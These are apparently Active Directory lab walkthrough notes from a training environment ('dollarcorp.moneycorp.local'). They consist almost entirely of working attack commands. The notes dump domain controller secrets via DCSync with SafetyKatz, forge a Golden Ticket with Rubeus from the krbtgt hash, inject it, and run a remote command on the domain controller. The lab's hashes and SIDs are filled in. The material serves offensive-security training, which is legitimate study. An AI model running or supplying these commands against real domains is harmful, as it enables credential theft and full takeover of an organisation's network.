**Extract secrets from the domain controller of dollarcorp.**
```Powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "lsadump::evasive-dcsync /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /all /csv" "exit"
```

**Using the secrets of krbtgt account, create a Golden ticket.**
```powershell
Rubeus.exe golden /user:Administrator /domain:DOLLARCORP.MONEYCORP.LOCAL /sid:S-1-5-21-719815819-3726368948-3917688648 /krbtgt:4e9815869d2090ccfca61c1fe0d23986 /ptt
```

**Use the Golden ticket to (once again) get domain admin privileges from a machine.**
```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "kerberos::purge" "kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-719815819-3726368948-3917688648 /aes256:154cb6624b1d859f7080a6615adc488f09f92843879b3d914cbcb5a8c3cda848 /ptt" "exit"
```

```
winrs -r:dcorp-dc cmd /c "whoami && hostname"
```